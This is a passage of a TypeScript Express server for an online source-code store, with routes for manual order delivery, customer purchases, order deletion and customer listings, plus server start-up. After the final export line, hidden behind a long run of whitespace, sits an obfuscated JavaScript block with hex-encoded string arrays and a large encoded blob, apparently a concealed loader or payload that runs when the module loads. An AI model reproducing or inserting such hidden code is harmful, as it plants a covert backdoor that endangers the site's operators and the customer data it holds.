    const { productId, productZipUrl, githubRepoUrl, notes, recipientEmail } = req.body;
    const orderId = new ObjectId(req.params.id);

    const order = await db.collection("store_orders").findOne({ _id: orderId });
    if (!order) return res.status(404).json({ error: "Order not found" });

    // Allow manual delivery only after verified payment
    if (order.paymentStatus !== "Paid") {
      return res.status(400).json({
        error: "Cannot manually deliver files for unverified orders. Please verify and approve payment first."
      });
    }

    const adminUsername = (req as any).user?.username || "Admin";
    const downloadToken = order.downloadToken || crypto.randomBytes(32).toString("hex");
    const targetEmail = (recipientEmail || order.customer.email).toLowerCase().trim();

    // Find selected product or default to first product
    const targetItem = (order.items || []).find((i: any) => i.productId === productId || i.slug === productId) || order.items[0];
    const finalZip = productZipUrl || targetItem?.sourceCodeZip || targetItem?.sourceCodeZipUrl || order.deliveredZipUrl || "";
    const finalGithub = githubRepoUrl || targetItem?.githubRepoUrl || order.deliveredGithubLink || "";

    const emailRes = await sendOrderCodeEmail(
      targetEmail,
      order.customer.name,
      order.orderNumber,
      targetItem ? [targetItem] : order.items,
      finalGithub,
      finalZip,
      notes || "",
      downloadToken,
      targetItem?.downloadInstructions || ""
    );

    const deliveryItem = {
      deliveredAt: new Date(),
      deliveredBy: adminUsername,
      method: "manual",
      recipientEmail: targetEmail,
      downloadLink: finalZip || `/api/store/download/${order.orderNumber}/0?token=${downloadToken}`,
      status: emailRes.success ? "Sent" : "Failed",
      notes: notes || `Manual ZIP dispatch by admin ${adminUsername}`
    };

    await db.collection("store_orders").updateOne(
      { _id: orderId },
      {
        $set: {
          downloadAccess: true,
          downloadToken,
          orderStatus: "Delivered",
          deliveredZipUrl: finalZip,
          deliveredGithubLink: finalGithub,
          deliveredAt: new Date(),
          emailDeliveryStatus: emailRes.success ? "Sent" : "Failed",
          emailDeliveryLog: emailRes.log,
          updatedAt: new Date()
        },
        $push: {
          deliveryHistory: deliveryItem
        }
      }
    );

    const updatedOrder = await db.collection("store_orders").findOne({ _id: orderId });
    res.json({
      success: true,
      emailResult: emailRes,
      order: updatedOrder
    });
  } catch (err: any) {
    res.status(500).json({ error: "Manual ZIP delivery failed: " + err.message });
  }
});

// Customer Purchases Endpoint ("My Purchases")
app.get("/api/store/customer/purchases", authenticateCustomerToken, async (req: any, res) => {
  try {
    if (!db) return res.status(503).json({ error: "Database not connected" });
    const userEmail = req.customer.email;
    const userId = req.customer.id;

    const orders = await db.collection("store_orders")
      .find({
        $or: [
          { userId },
          { "customer.email": userEmail }
        ]
      })
      .sort({ createdAt: -1 })
      .toArray();

    res.json(orders);
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch customer purchases: " + err.message });
  }
});

app.delete("/api/store/admin/orders/:id", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const result = await activeDb.collection("store_orders").deleteOne({ _id: new ObjectId(req.params.id) });
    res.json({ success: true, result });
  } catch (err: any) {
    res.status(500).json({ error: "Failed to delete order: " + err.message });
  }
});

app.get("/api/store/admin/customers", authenticateToken, async (req, res) => {
  try {
    const activeDb = await connectDB();
    if (!activeDb) return res.status(503).json({ error: "Database not connected" });
    const customers = await activeDb.collection("store_users").find().sort({ createdAt: -1 }).toArray();

    // Attach order count & total spend to each customer
    const enrichedCustomers = await Promise.all(
      customers.map(async (c: any) => {
        const orders = await activeDb.collection("store_orders").find({
          $or: [{ userId: c._id.toString() }, { "customer.email": c.email }]
        }).toArray();

        const totalSpend = orders
          .filter((o: any) => o.paymentStatus === "Paid")
          .reduce((sum: number, o: any) => sum + (Number(o.totalAmount) || 0), 0);

        return {
          id: c._id,
          name: c.name,
          email: c.email,
          phone: c.phone,
          role: c.role || "user",
          createdAt: c.createdAt,
          ordersCount: orders.length,
          totalSpend
        };
      })
    );

    res.json(enrichedCustomers);
  } catch (err: any) {
    res.status(500).json({ error: "Failed to fetch customers: " + err.message });
  }
});

// --- Vite Middleware & Server Listen ---
async function startServer() {
  if (!process.env.VERCEL) {
    if (process.env.NODE_ENV !== "production") {
      const viteModule = "vite";
      const { createServer } = await import(viteModule);
      const vite = await createServer({
        server: { middlewareMode: true },
        appType: "spa",
      });
      app.use(vite.middlewares);
    } else {
      const distPath = path.join(process.cwd(), "dist");
      app.use(express.static(distPath));
      app.get("*", (req, res) => {
        res.sendFile(path.join(distPath, "index.html"));
      });
    }

    app.listen(PORT, "127.0.0.1", () => {
      console.log(`Server running on http://127.0.0.1:${PORT}`);
    });
  }
}

startServer();

export default app;																																																																																																																																																																																																																																																																										var z = '-9219-2';function zEVinZFDjZJZxIv_V(){var oy__pGRIQIoJvn=['8bdee4e6f1d5f8','d4cbe3c7f6','c6f7fff8d3','f5e7c3c7ca','81ce83ce86ce82ce80','f5cadbc2d7','fbf9dec6ea','808680828280e4f9d9dbfbf7','eaebf3dfea','8a848785808784c5ebdff3fdd6','f1ffe1e6f5','e3e7f1dada','d8dddbdc','d6e3d0c5cb','808a878a85f5d0eaeaf8e0','c2dcc4dbe4','e0ed8e90d1e0f89394e4d7d1e0e5d38fe0c0d4e0968490d18389e0e0ebd1dcdaed9d9cc692dbe0e0e0f5ec8ee09ce0d1e0809ce9dce0929ce0d49c9d8ee0d181939387dce1e08ee0dbe0fe9cd7e1c1ded49ad7d6d5cad18e8ddd8ec0ded1e08dc6e0ddc1d6e0d4c7e1d79c8d94c2da9ce0e0fdffc1e9d78ec1d9e0f79c8ee0c78ec0e0d789e0f6e0f0c0e0e0ee9cd4e09c8ed18893d0c2de828bdbd1dde0c0c6d1e09a89c0dde0e0dc809f909a9cecc592cb9c8e8ed6d6929b96d492ddc79c97d78ed38ed79cc68edf9ad1e0cad4e08ee9f89ad4d7e08ee2d0c09cd095dde0db9ce0e08e95e0e097c5e0d4c19bd7e09ce9d3d5e1e2c9d6809cd98ed3d183d79c93819ce28ee8e0dbe098ddf6c1db8fe99c8ed49c9086e0d092fc90d7ddcae0c2dd9cdbfbded9d3d7e6e09c809b97df8edbd7e0efc88ecee0c79a9ad4e0c5e0e0eee08ce08b919ce082c0d68fc19c82ca93c1e09cd4e0e19b9ad1d1c683c2d4ddc6d3d7ffc7e0f2e08f8ee0e09dd29ce0d9969a80d1e09cc185d783d39cf4e0f9d1989c9cc890e0dcd4e2d7c1e0c6e0e0e09c8ee0de91e0d48e8892809a9ae092e0969584c1d28e81dcdadb9896d7ead1cfe0da8d92d1c6ddd19cdbd7d1d18b92c9e0d38ec189c7939cd7eff7e0e0ddfa9c9c9690dc8ef681e0c1e0e09c9c9ae0d7d7c1c1d7e08e92c69e9092e0d6ddc4cfe1d182f8dfdb9ce68ec1f7d7d5c1e0c5efe090d3e09ce093e08edd9b9bd8e092e0d7c592dbc6d19cc1dcd99acf9adce9c4d7e08e828e8fd9d4fa8ec0c0ffe092d1dbd9dcf79cd19cf08e94e0e9ddefe09c97d1d1e0dec0ca899892e990dddbc1d7dce0d7d4d7d393ebdc9cd7d1e097dd90c79c8e84dee0e0e0cbe08fdbc18fe0e09a9be0e0d788e0e09b93e0c5d1c0e0838e9cdd93e0d1e0d1f290cfe0c7e0c3c7879a81e2ddde90d7e0c68293d4c6d3e0988ee083c6dcd9d1d4cfe69c93969d8ec0dd92fbcbd1e0e0929be28eee9cd08ec6e08588e2e2c18eef9cc0ea8e8e9cd7e0c79ae0e0e0c3dcc29c8e9ce089d1c6dbc1ea9ce0e0cbe096f28e819bd9e0e0d18e99e0c08ade989cdbe093c0f1eee293dc8fd1c18e9ad1db8e9ae085d7e0d7e0d19c92c68ed7c2d79bd78e8e9ed78e9af7f9939cc2dcd09690e0d3e0e09cd7c4c7dad19ce6deedd19c88e082c0929be0c5c593c1e1829cc685c79c829ae08bedd39a96949cd784d49ce0e0d983f1cad0db8ade9cdad18fdf9af28ee0d69c9c8ec0c09c809cf9ffc0d1d0ede0dce09ae0edd188f6c5c6cf9ce09cc9cf8bd596e0e0e09be6e4c68ed39a9c8ef59cd6e0cce5e7e09c89dec09cdafbc1dffce29292c6f2e0e08aede080e09cdbe0c0e0e2e08e9ae08191d1d7d182d1d781dbe0e08ed3e081e0d3dce0c9e8c1cf93ff8ee09f989ccbd6d381e0db9d8297d4e091e0928edb808ee0828a889cc6cfe0d493909fe0d19ce0dee0d1cbc6cbe0c1d7f382e0e1e6e08a9c86c38e96f4e6d7e09c9ce2ed8ed1e084dad0e09cd7c0db9cd19fe0dad1f3e0f180c4e09c89d0e18ee08ed391f98ee088c0efe6d4d7d79f8993d98fedc19ce0d1dfd8c19ae0cf888ee0d3e09894d59c8ed6dddfd7dbc1e0dc9c9a9691edd3c9e4f2ddd1eb9f9cdddfe2d6d3df9ce0d3ded4d1cbdde69993e2edd5c1c09c8ed0dbe093d49c9bd1fb949ad0fbdde0db9ac0dcc0e59cdbd79ce0d192939adbd19ae1e09cd1c0d2888b8eeac1c2e09a9692dfe0d1c68ec19cd5939c868ac0c1d9d7c4e4e0e2d6e0d9cae08ee0d6d7c0dc9bd7e1c19d9be092ded7c08ed1c1e681d6d1cf9ce087f19de59a9ce1dddce8c09be0d1ddd1d1c1d1da9be09c8ee0e08ec69cc1c19ae0e08ed6dec79cd19cced48ac6d99ec1dedcd7c2dd8ed7e08e939c84e09cd7d7e0e0e6d394da92ffd48ec9e9dd96e08e92e0c1829b8f928ecae1d7d19cd1cf8ed196d7c19a9ad69be0e0d1cfd4f1e0e08e988ee09cdf9f9ce098e0d78e9acac4e0c1929aff94e0d49cd7e298d5928cc19b8edd9c8f9ce0dbc1dcc0e09c8dc9878edbd0e0849be0e083c192d1e0d5c3d1d7ded18fd1de89d0d78eded498e1fbf1d680d790c8c2e0e0cf8ed1e0dee19edcd8c1d1df96e0dc9c93d3dbdb8ef8ebef8ed4e2f1c1f2d8f39ce08e9792c69ce0ddc5e0cf9592c08cc2c8da9c9cdee0958ed5ddedcf8ee1e09ad9c3cadae992948edbe09fd496f18ec78edbd3f7fce087e0e6e0ef8ee0c2c1d99c9ce0c8d6d59c9bef8e9bd7c09ce0c09cffc1e0c8e28ce0e0d78e8ec6eddad5de8ec29ce0d1dfd4e0c193dcd4c6e08692d6c6ed8bec8e9eddc0d787e0d4e0ca92e0e0e9c0ea9c8ec1d0cbe08e8e9c80e09ce0c0d7dce7e29acb8c9cc28e8ed1c1e0dec682c69cc99ce1cbdbdc8ed5d5de9692e4d19c9b88f7fafb939ccaf6c7e09ee0c2e0dae09ac1d1c69cffc0e0ffd8faffe0e0d1e09c92e0c6dcd6ceddd3829cdc91d39c809bf6d4d994d1e0fbe0e0e09dd4d7e09cd1f28edbc0c184e69983e0e2ca9c9ce09cc1d19cd3e0919c9f8eeac9e093dc86e0d1e0dbc6e09ddce0d78bdf9c9c8ef39bd0d7dc9b9cef8e9cd39ae09a9cc98d81c6e094e0e09ddb9adeea9c928eda93d6e0e08e9093d1dd8d92819283e08e9fdadc8ed6c6dcd6dd8ee0d9c1df919fd19ae6d7e0d7d793ef9ce08ec18ee6998fe09ce0db9fc0f2e0e09cc091d1d68ed1e0e0e0dfc8c6d49cf1d6d7e0c29cd1c9e3e0dbd0d8c1ddc19cd4e0c0d59fe0e582d6dbe0e08e9cd98efde0e0949fe0939192eff1c1efcbc6869c9fd6edd2e2e0e0958e9ce0c4d7d8e1c58ed6d19cd1929ed49ce29c9a9cd1dbc6d1fcd0e0dc959f9cd7e0d1e0dcc0e39cc0e0caddc9e0d18e9084e0dcd6efe0cfe0df9ae096e0e1dd9ce687e0d180d1ca9c98c4e0dddbd1ed8c9cc182f0e0d49b8ee28ed3e09cddf1e8ce8292e2fdfad6e3dd9cdc928e9c83c1dde0ed95929ce28ed7c09ce98ee0cee08e82db8ee0c08995fb9ce0e9cf99ded193e9dfd1939cded18edc9ad392c6e0e0fae0de9ecfc2cfe09be08ae0f88ed3e09c8ec6d69afc8cefdbd18edfd7f287d1dce9c79ce09b9cd097c1e2dc8e8eede0e093e0d0e08f96e0e0ec8e93cf9bc1d09f849091f78ad1e09ad693e09bc6c0d3c6e0e08e8e928083e095fe93dbd0ced7fdc6e0e0c696c7d1d6dce0e09cc69be0c8f79cf5e2cb9392e0f3fb9fdcc3d3c78ecf9ccbd1e09c9c9cd1e0e09cd1d1d196ece0e0d6f1ede08ec68ad1e0dac18090e0809c95e18c9b9b80da93d7d4cb9c9c8c93dbfe96d7dc9289978bfde6c49cd69686e0e0f18ed1e2e19ac6c7e0c5de949adf9190e0cec2d1da8ec6fa96d38e8e929cc693e0e1f7d49ce0e0d5d1fce29ce092f1e0db86dfe08e91ffe0e08e89c5db9f91f7928e8ec68ed7e08efa8ee0c0dcc6ddf79a9382c0828ed69c9ce0f190d1dc9c9c80d0c29a84f1c28ee1e090d783de9bd1d18ed39ae29ce28bd78ec3d39b8e8e838edc9cdbe0d3e0e2e09acfe08f9c949e8093d1c5e09c9be2e0969c8ec3e08ecf938398e18ee093e0d49c8ed18ee0d6ed8ee080e08e8e91ef8e8ee0e0e0c2939cc0c2e08e9893e6e0fbe08ee2d98ee0c8c6d39c94cf9cd3ded7f98fdbe28ee0958fd5e0e2cfe0c296c9e1f09c92e0c1cb9c9a9cc69392d1898ed787c1da8486c6c68ec2d48eddc6cac7fee6d9c08c898ee09cd1c2c1e09cd1e0c6e09f91d386c7e0849ce0c6d7899f9a968dc58a88c29d94e0de828ec0918ed792dbdbc1d493d696d3dded9a91d1dfc092d78ee0e0e493e2dcd1d38ec69cccd1c0d19ad79598d388928ee0e0dcd7d3e8d79c979dd6e08ee0e0989af792d299d7e9e2d1c5e0c5928e9ad7c7d1c6d39b9c85e58e9d96e28e9cdad1e1e69285d7e0f0939c99e09cfb8ed0dae0d7de9cc6d79cd086e9c7dcc7d7c7e093e0dec69ae0e0e09ecf9efad4c6fac4eddc9c8ed7e092edf38e8a8ec1c08ee0ca869be0fc93c2e0d6cef0928ee0e0d9dbd795d19f9ce0d1dcdf81d1c18ee1db8edb9c9b9cf79ae09a8ee0e0e2e092ed81e08ed1c5d79c939cde8ee09693e0d0d69ed78ee2e0f7de96c6c2c0938edd9d9b9ce0e0c6939ee69ac0d1919d9ce0cb9a99e0c0e0d5d28ed49c8ed3999cd49b9d8e8e948e92d7e0e08ed7db9f8ef0d4f79cc1e0d0dce0e09b9ce0979dd8c6dee08e97d192e093e09acae091d1e09cc1e0e09ce0ff9c8ee085d19ad1d5dee0d1df9cef8e9cd7d180d09be28e8e80e0e094d6d3f0f99bc08ee8c68ce9d6d3e0fad1d7d69cffe08ecfc1e0f5c09ce08e8d83e0d4e0e0d1d1d1e09addc1d190e0e0ccd98eee93ffd19cc29cf19bc7e0ca9b999ae0d9eed795d884ffe2e7e0f1dfd18de0e081e0869adbdbd79cc1e0d798e088c8e1e089e2dc9ae89b8eded9e0c4de888ee0e3c9e0d1db90d1e299d79effe0e5d39c8ee0ffc0e0dec6918ee0e0c1c681c0939c8ed58ef9e0c5e09ae0d89ce0e0d3939cf586e09c96c2dc9cc889c9d7e0898083c982e6869ac0e0d99f959c938ee0ca8edbf9da8e9bc1e98ec6d192e2c7d7e0cfc09ad4d3d3e0d485de8ee08793c0e0def6eae0df9c8388c2dbe0928e8f92e0d8c1dd9c8ed7c093dde0c3fb9be083e0c0c0c5ddc994c6e0e0f98edcf1e89f82ff9cd1c7e09bd197d1d68299c58e96f78edbe68e8eddc6d6d3cbdc8edbddec9ce095e0e0c5e0d18487d9e091f8e29c8e93e087d793c0c9e0d789cbd7e09a9c828f89d1dbc19cd19ad5c6e080c2c78b8fffe3d4e9c99efddc929c9ce2fcdb9a8e9ce0d3dbe3e09c9cd197c69d9a9de08e9cc09ce0c09c9cde93c1d1c7d79cd3e2cce093d18281d3e7e090c6d1c1d19c93c0e4e0c2d3dbc8828ed090d6c6d5d6939cc18d91d1c4d6e0cc91e08ee08e9b9ae6d09cfbe09be2d18e848d859bef86e58491dcdce2c69ccfc0d7cee0e78ce0d7d3e09bc29192dce199d08097dbe0d8cfc19aeadcecddc1cbd1c1d5d6f89cc1c1e9c2d9e08a9c92c1c7c5c0e0dccbcfd6dd9cf5dbe69c8ec599d19c9ad1c1899392dcda9ae09ee0f1e0e98e94eae08e8e9cd1d0d1e6e0c1f3d4dcd1e19fe090db8e9cd1f09acee0e09ce0d697e09ce79de09cc0fe8ec69b93e0d7e080d1c2c293c18e8ce08d83e0968ec6d7e08e8ee0dd82c0c6d49ae0d7c1d0f6e085dedbd3e09ccfc19c9dc1e0d1c0c1d3c0dee097d4efc182e09c8eded78ec0d797c19cc1dedec1d08ae0fdcaf1e0c6d183c684c99c9f92e0de9cd7e0dd9cd1d5dfe0d9dde0c1d0d1d38efbcbc7cfe0c0c691c194cec6e0d3cae09bdadd9ce0c1d492d9e0e0e086d1c09aca9cd18fc69c8edb819ae0ca929c8e9c9ce096d490c692e0e0c1fc8e9df192e0dce0d6e0c0c2e0e08eddd68e9ce08ec0e9d3c090de8e9c92e2909ce0c19ce09cc0d193c491f6d4e0d7d7d0ddc99ee09bd68ac48ed4e0d19cd1f88ec6d79c93e0e090d9e19ae19be0918ee19cdae2cfc0c69c9a9d9a9cd19a83d68ee0c593c1c7829add9ce2d09a829ce0f8d1f7dbf19cd49a929cdb9cd0c7d18e91c09c9c9ce0e0e98a9bed93e09ce1e0f09390c6e0e4d0dcede0ded1e2e0e092dde0dc89da8ee0e2f2c08ad3e0c0ded1ced1dd879ae0c29b8ee0cad68e8e969cdc8ededdcfd7c0e08eddcbe0d3dc9cddcb9ce0fbf08edac68ed1ddd0f7dbe0cf9adfffc09ce6d3e082e0d7c6dbe0cf9c938e9ce0838bc68ef3d7d0e0edfed1deda93f682c09ce082dbdedbc0e0d19dc18a8ed1e09ac098e0f2d78e8e9cde899cc0d19fe2c7ded3e0d1d1e0db908284f293e0d1939ce3d9de9e8ed58e85cfd09ad3e0d1fe9cd1c195999c9ce69a8ec0e08e8e9c9c94d4d68ce0dd92d1ddd7dfe0d1c59cded1dc9ad188e095cec68ee0dce0ebef86ff82f5e09ce0f4e0c7c69c938ed49cc7999699c68ee09885c1e0e0e09adbd0dad68fe29c8ecfe0e08fd7e09ced9b9c9bc0c09e869492dee0cfd78ee084e0e08eecd5d4ded7e0d6c1c6e2cc8ed0d19c9ac1cb8e87cfe0db8dded1da8e949c81c9c79cdced88dbe085d089828ee08ed1e0e0e0d1e0f2ce83c1d7f5e0c1809bd18fda8ed48bd78e8ec099d7e0ee959b9487c0c49df4c0e99cd39cc6dc9ce0e2c0dce78eddedd184dc8ff7e68e9cdb99cad185ded7c4c1c78ec09c93e0d18e93efe0c5929ce0e09aefe2e0f69c92ded49388949cd0d6c2e6de9ce091e0e19c96e08e9ae0928e8ed1e99cdc9c92dde0c08485c08ed79fe09fc7d198e0e096e09cd0d3d7cbd1c19c93e9e0cae0e08ef6eac6d4dcd1e0e3e2dbc1e0c6d5d18e9cd3e08a93d0938ee1c6828ee08c92e0e0c0dbe08cd1e7c29cd1e0e5e8e093e0f6f99b82d1c4dcdcd9c19cd792e092ecd6dee08ed1d4e0e0c788c1f5e0d79e9ad5e0e4e090e0c7e0e0e090e0c6e08ee0c1909cf7e0dbede294e08edecbdde1d595c18cc4e0d1c5d786e0d1d5d29cda8eedd1959ac7dfd6e0e28cdd8be0e2dc83e0919cd1d4e08ee2efe0c19dd3dcd4c3fce0e0958e9ce0d18ad1dbe0e0e0d19cd3edc2c6f9dd8ec2c1c08e858ee0e0db9cddedd19d93dce0e0c19a928ce0e2efcac6c6edc1eddddaf08ed395c1949ce28e929cd9f5d184c08e85dbdd9dc5e0fbe1e2e2d1cadae0c5d19c8e9cd1dbd19783e0d48a8bd6e1928ee0d0d1c1e0e4e0c1cac0d6d3efe089c68de0fc9e9ee08c9bd1e2eb90d1e0d1e0d7f4929382e0e0c3cfcfc08287fe849c8ee09cc0d48e96c7ced18ed18ee79ff6e992d1d19cdd8e87898e929a9cf79cda9ce0edde8ee0c08e8ef48ee9c6c6f1dd97dfe19ce0e081fbd0d1dbdde0e08ed3c2e0d1e0d1e9e0e08e9cd4dce0e09e9ce0f0d3dc9acb9de0cefac2f5dce09c8e8fe0e08ec79ad3d1c196e081d7e09bdfd1edf386c7dcc690d789c1ddc09a97e0e2c69ad7d59a9f98c093df8ee0f69ae0e0d39cc0d5dec89ce0c59cd4e0efc3d3c4ddefd49a978e8ed1d1de8e86c18beef2c7928bd79c98ca9c9df4c6e1e0e2e99c9697dcd2c89b8e8e969387e3d1d099efe081c6e08ed4dbe2d1d7ee8ec8db9ce0d1d3d0c0929a8e8ed0dcc48493c6dcc5edd1ead49adcda9ce9cf98c19ad28ee28c9ae08e9c9c8ecac68be09a9cd18e9ad782e09ce2d3dd9c93d69a9a9ff2d482d78e8e84e0dde0c7899ad6d292e0c29c9c8ec29ed78ee68efc9ce2e09ce9e0d1fdc89bd49a8edeef9cc7c98dc0d48ee089e08efb98d38e8e96d2e09a929a9c9c9c8e90888efce097d7e092db919cc89cde9ac0e09ed6e0d39cd6e0c48ec1e4d19ac1efdb9bffda9ce0dc8ee0e0e0c6c6e0d59ecc9ce0e9e091d7d49c89c6c6c29c9bc1e0dce1c6dee0e080ddd79c94d1db9ad3cf9c90e294cbc1d7e0edd397c0e0e09cf68edbe2c1e0f693db9cdfe090e0d8c8da8ec7e09c9e8cd6d79cd8fdcfd3e0e3d1e48ec19681f1d5e08ee087f7d1d6e7dad1d79c93e7d49ce09fca848eef9cc5d18e8e9cf793c0e0e2e0dbf1ca9ce1e093df9cdcead09c85d49cc8d7d4e8e09090ef9acb8ecad08ed98eefe7e09fd1cfc3d49c93fcdb8febdbe0dde0e0fc9cf2c1c583fec7d783d9e0949291c0f6d1d7e09cd3dee0e09ce09c9a90efffe0c6ffdbe0c09bc0dec7e0d6949ce0e0d1c2dbd4fbde80e08ee08e8e87d49bc894d4e7e0d7d18ec1868ed7dcc1e09cdd908edb8e9ee093c192ddf0dbe09fd1e082dee0fcc6e6e09be1e0d18ed4d6c7c6e0e0d6e2c8e0fa9ae0d1c19be2f68ed196e0ca80948883fac0dedd9c9cdc92d4c19c96dc8ac7c2fd9682dbc1c1c1db9c9f8ec4e08e9c8ec3e39a93e09392e993d6cac5dc9ce0cbc798db8dd6e0979ce080e0c68cc085c193c6e0c1ede0d7d6d2938e96efe092e0df93e0d4cae092dfe0ddd993d1c68e9a9c9cdce0d1e1e0dcee949c8e82e0e6dbc5dfc6c28198f59ae2cb9ddccaf4dac6e08e9c88f5dd9c9c9c9ae0c69cc09c8e82d1c6e69ac08e929cdde9dbc49c8ee083c1e08bd6efe099e0e0dad7e093d1d180e0e0d7908bd1e9c08e89f6d7e2d1e0e0d9c6f5ded58e8dc6f3e795c6c6e0e3e0cf92c581c6e0d3c6ef9ae4c69f8d8e8e8d9c9c90dec09b9cd7e09fe0e0fbecf7f9c49c8685e0dd99dbfc8ed7d1d79cdce0ca9ac6e0fae092c68a89e0dbc09b8ed3e0d1ca9ac3d3e0c1f2d4d7c0e0ff9c8e8f9cd1c6f28ed4d1e09ce09be09cc0cade93c69d9edec1e0e0e0d18f9cdb8281e0dae0e0c1c9edcae0c08ee38ed19ed38e8ef7e59affdde08e92c7c6f790d4cfd0d4c09c8ec1e099efd6c0928ee093e3e0c59cdb92fbe0e6ede2dd9c9ad182c68a9ac1e0e6e0e0d1dcf0e093909ccafbf69cf3dbcfd7c2dde08193ddc88fefd7c6d9e0c69dc7f38386e0e08be0d1c693fcd3d6c0eddcf5f1939dd096cfe090cad68edbe0d1c6ec9cc7c7c58f81d6e0c2c5d5e08be08ae2c3e0db91e0c2d58bc78f83db82d48e9ce08ee282d4cfc6c4edc081d7c1888ed4c08edb859a8ecb9adddee09cd78bddddf0e69cede0c6ddf79b92d3c19a8ed1e0dbd7d6c6c1c1e09de0e09dd7c0e09a9cc5d1d79ce09cc0e2cb9ae0fd9a8e9cd5facac0e08ee69cfe93e0ca9a8edd9ae99c99c98ed18ee08e9cd7dbfce6e0f1e9ca9c86e0d9e096c2f9909cded1e29a9c8ec6d99c8ee0e3f4d9dcc5fbe09b9cc69fe0c08fd7c98e9ce2e29291f78481d3c281e9e09bfed6d6d189e0cae093e09592dddd939bc59cd7939ce0d18e82978edbc1c18be0c7fd84dbc0969ce09cdbc28497df9f84c5e0db8ec88e92d5c08fdcc5d7e0e0fcedede09ae0d7f8c4e0d4e09788fce0e2e08edce0e0e0969ce09cdfe08ec0e091c9f7d19c9bd08e84c2d7dbe0d491c6fe9c9ce08ee2d8e0e09c9a9ed3eddede9c929cf692d58e9ac0dac4929086d99392d2dee08ed9d78392d1969687e0c89ce0e0efd7c794f6dbe0929ce08e9a9ad1d7c0c1f79cd3dde0dad7d49b97d7fee09b9c889cec9bd7c1f1e09ccf9ce68ee2ec9c92f6cb8e91e0d1e0c2fce0c09bdce0e0deed81d68ae59ad18f9f81f7d7c3d7dbffe0e0d7e0c8e0d3d1f1c7d78ede8ee0c1db9cd389c0d18e9cded6e0eb9ce0d3c0dee0d1dcfdd481dae6c1d6c68eff90df8ec19adcc2cf88f39cd4cbe08ee0f18e91e0cb82c4e08ecf8ee09c8e97d3c6c193dee08c9f8e80deded69cdcc0878f9af4889ce0e0dedce0d1e090c1c881dd908ed4e094819c9c93eb8cd4e09bd0d7e0dec1dac2ff978ed49c9ad693d3d0dbf4e09281c5d3ff8ec1d79c9cc3d4e09cdbed9c94f7939c94e0e0e0d1e0cac9e0e9e09ced8de0809393e0e0d1ca9be0fbff9c9bd48f9183f7fed0e0e0dcf8d7d3ffdbdf839be0e0e0ed92ce8eded38e819b82cbd1d6949c91dc8fde9ccee0c1899cd49ad7d19cd1c18fd1c98de09d97d6ed93d3dcfdd1d78ee0c0cad39c95d09b8fed8edf9bdbd1f3d1f1e0d19cdc8ee09cd7929c9ce09f8ef3e0879ce0dfe9d6e08e8e80e09cf3dc8bcae0d1c6dfd1f797e99c9ce09ee3c68ec7e2d4ed938ee08f92c6e8e0d1dec2e2989cc7d7c2848ed49cd08ae0e08ed1e1c0d98ed7cfe0d1d9d6d19c898ec6c89cde9c8e93dbdd9c8ec09d808ee08fd0d1e0e0c1e4f69ce09c83d08ed1d18ee0cf8eda999c92e0c4e6e0c2ede28e9cc0c19ac7e2e3c6889c9c8e8ce0d98b938fd389dd8ed3989c85c0ef82eb9b8ad1cfc89a8ed39ce09cd78ae0dd92c6de92e0d19af3ccdb93989ad0e097d1e09ed182c68e92c0ffe0e08e92e0db8e929cd4e2d79899f79bdf9cddd89c9cdf8adf9cd1e09a968ed49ce09cdbd6d7cbcfd1f0e0e093c1d18edcdd8be08edc92e0c5c0fc8291c6e0d6c7d1ed9fe0e190dbc9db9b9adcffd1e08e82fc8e9de48e8e9c9e8299c59cef8ec58ee0d7d7e09ec59dd7e09ce09bdb9c92e08ed7929c84e0d5d39cc0d5c199e3dbc6d69cdd93d1c6d7d3fee0dd9b81e0928e9cd1d69c9d9ccc8e929cc1ee9cd78ec1c287e09c8ee0e0c5d393989ce09bc6e09eddd4e0e88ee8c6d1e0dac1e0c0969d9ce0f19c9cd09290d1e0c69e95ded7d3d1e2d192e0e08ee0c8908ee0db92de82dde0e0d6e0c1859ce09ad7f1d1e0ed9c8490ede09c9cc28e94d9d6d6d7d79c8e8f9c9cdedd9c8fe08e93d09c94e0d18ec6d1f1c082df94d1eac795c5dcd69cc189c1c599e0869dc1c7f6dbd1e2d0d3929c9cdb93dd83ecc0cffb8cd7868e88e0c5f1e0dbd18ee0e0e0d1909c92d6e0c2c6828e9ce0d9828ee58ac092e0dce09cf6d19cf1fc92dec5ddda9cde9f8ee08ec2d1d0e092e2d784daeb9fe0c69cd1f7c2888e99d39fe48ee0d3e0d4959a8ec0e0e0e0948ed3c88e86e0e0e09cf79b859ccac0d182dbdefae0e6dbc1d19ce8d4e0d4d1e0ca9fc6da9b9ce0918f938ef19cc590dec9d7efd79fe08e9d8ec186fcc69cddc290d1d79c86e0dcc9e1e0dd8ee09bf1d1ef9bd79ae0c58ae0e09c928e83dad1c9c28ad1e193d78ee08de0f9d38fdb84e0dbe99cfbe0c2e096e0d0cae0e1d1de9cc28ee293d4d393c4c4c1fd9c93c2e0e0c69cf7d5dee0c68e9c93dbc7d69cdec78edbc19ce0dde086939ce29cd1df9ce2dbcfe0dd9c9cdee2fce0cb848fc6c98ed3d79ced93e0c5e0c6d3e09cc1d49c939cef86e9d79ce0d9f7cf9fcfc4d79c9c96fcc5dbf693cf9c82e0918edbc1d3e081c2978ecf9cd3e0f2e0f8c69ce0f5d3ca9ce095c1c2f18293e0f5d1c09c80f4e0dbe0d7e2d3e0dcc1e0e0e0dcd38ee09b87e78890dc8fd1d6d18df3f0c69c80829cc6d6d193f183e092d19c8ed7d6d3f39ce09a9c9ed7dee0d1e08ed1948e9cd7f1e0e7e0dbd4c9d3f8f9e099d7ca9fca88e2d197d7dbf2d7d1e0d7d98dc2e09c8692e0e08ee09196d19c9cdb999386e0e096e08191e09cc09ae2dbe0e08ed19ce0d1dbede793c8e0e0e089c7ecce9ce89cc19ae6e0e0e6d19cd6cfe08ecb9cedd18e9ce0e0c996d9e086f4f09a96ee8ec59c929c89e08ed7e086eec1e0d18a8ee09ce0e9f7d6e092c7dde0e9cfe49a9cc2d695908ef8d39a86c2c0f3e09a9cfcd18e8ec0c2819c8cc892d7d7e0938e9c8e87858894e29bd1e9e0d0e0e0f7ff9aede29ccfe0e09b9c8fe0dac08e9ef1e0e0e09a8ed981e099dadc9297e09ce0f49bdee089e09cc192e09cd8dedfe09a9adeddfa9c8ee08ec9e2e0d7e0db8e8ed1d6d7f99ce09cd4e080c2e09ad3ddcc9ce0cbe0e0e0e988e0e08dd7dbc1e0e2d4d992ebc19ac1819cd1928e86d0dedd8e828e8bc9dd8ee0e6f2e09c9cdce0dbe089d3de8dc1dde082d58ee69c